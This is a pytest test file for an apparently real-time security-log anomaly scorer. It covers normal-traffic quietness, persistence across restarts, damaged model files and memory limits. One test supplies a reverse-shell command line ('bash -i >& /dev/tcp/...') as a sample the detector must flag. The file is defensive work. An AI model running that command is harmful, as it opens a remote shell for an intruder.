import copy
import json

import numpy as np
import pytest
from conftest import normal_events

from primary import realtime_scorer
from primary.model_health import CANARY_EVENTS, ModelHealth
from primary.realtime_scorer import RealtimeScorer


def test_normal_traffic_stays_quiet():
    scorer = RealtimeScorer()
    scores = [r["anomaly_score"] for r in scorer.score_many(normal_events(1500))[300:]]
    assert np.percentile(scores, 99) < 0.3
    assert max(scores) < 0.65


def test_attacks_stand_out(scorer):
    scores = [scorer.score_event(e, learn=False)["anomaly_score"] for e in CANARY_EVENTS]
    assert np.mean(scores) > 0.5


def test_reverse_shell_by_a_known_admin_is_explained(scorer):
    result = scorer.score_event({
        "event_id": 4672, "timestamp": "2026-12-07T10:00:00Z", "SubjectUserName": "alice", "computer": "web",
        "NewProcessName": "sudo", "CommandLine": "/bin/bash -c bash -i >& /dev/tcp/192.0.2.9/4444",
    }, learn=False)
    assert result["is_anomaly"]
    assert result["reasons"][0]["feature"] == "suspicious words"


def test_a_new_colleague_is_not_an_attack(scorer):
    result = scorer.score_event({
        "event_id": 4624, "timestamp": "2026-12-07T10:00:00Z", "SubjectUserName": "newhire",
        "computer": "ws9", "NewProcessName": "sshd",
    }, learn=False)
    assert result["severity"] == "LOW"


def test_scoring_without_learning_changes_nothing(scorer):
    before = scorer.state()
    for event in CANARY_EVENTS:
        scorer.score_event(event, learn=False)
    assert scorer.state() == before


def test_block_and_single_scoring_agree(scorer):
    other = copy.deepcopy(scorer)
    events = normal_events(40, seed=9)
    one_by_one = [scorer.score_event(e, learn=False)["anomaly_score"] for e in events]
    together = [r["anomaly_score"] for r in other.score_many(events, [False] * len(events))]
    assert one_by_one == pytest.approx(together)


def test_nothing_is_judged_before_warmup():
    result = RealtimeScorer().score_event(CANARY_EVENTS[0])
    assert result["warming_up"] and result["anomaly_score"] == 0.0


def test_broken_fields_do_not_crash(scorer):
    for event in ({}, {"event_id": "x", "timestamp": "yesterday"}, {"CommandLine": None, "SubjectUserName": 7}):
        assert 0 <= scorer.score_event(event)["anomaly_score"] <= 1


@pytest.mark.parametrize("learned", [30, 130, 1230])
def test_a_restart_changes_no_score(tmp_path, learned):
    running = RealtimeScorer()
    running.score_many(normal_events(learned, seed=2))
    path = str(tmp_path / "model.json")
    running.save(path)
    restarted = RealtimeScorer.load(path)
    # not only the next score: whatever both learn from here on has to have the same effect
    for count in (1, 70, 250):
        more = normal_events(count, seed=count) + CANARY_EVENTS
        assert restarted.score_many(more) == running.score_many(more)
    assert restarted.state() == running.state()


@pytest.mark.parametrize("damage", [
    {"version": 2}, {"rows": [[1.0, 2.0]]}, {"rows": None}, {"svm": None}, {"trained_on": 10**9}, {"activity": {}},
    {"settings": {"surprise": 1}}, {"rows": [[float("nan")] * 29] * 60, "trained_on": 60},
])
def test_a_damaged_file_is_refused(scorer, tmp_path, damage):
    path = tmp_path / "model.json"
    path.write_text(json.dumps({**scorer.state(), **damage}))
    with pytest.raises(ValueError):
        RealtimeScorer.load(str(path))


def test_freeze_survives_a_restart(scorer, tmp_path):
    health = ModelHealth(scorer, tmp_path)
    health.freeze("test")
    health.save()
    again = ModelHealth(RealtimeScorer(), tmp_path)
    assert again.is_frozen and again.status()["freeze_reason"] == "test"


def test_made_up_names_do_not_fill_the_memory(monkeypatch, scorer):
    monkeypatch.setattr(realtime_scorer, "MAX_NAMES", 200)
    alice = {"event_id": 4624, "SubjectUserName": "alice", "computer": "web", "NewProcessName": "sshd"}
    for n in range(500):
        made_up = {"event_id": 4625, "SubjectUserName": f"user{n}" + "x" * 5_000, "computer": f"host{n}", "NewProcessName": f"p{n}"}
        scorer.score_many([{**e, "timestamp": f"2026-12-08T10:{n // 60:02}:{n % 60:02}Z"} for e in (made_up, alice)])
    state = scorer.state()
    kept = [*state["seen"].values(), state["activity"]["user"], state["activity"]["failed"]]
    assert all(len(names) <= 200 for names in kept)
    assert max(len(name) for name in state["seen"]["users"]) <= 200
    # whoever is really here is not pushed out by them
    assert not scorer.score_event({**alice, "timestamp": "2026-12-08T10:30:00Z"})["novelty_flags"]
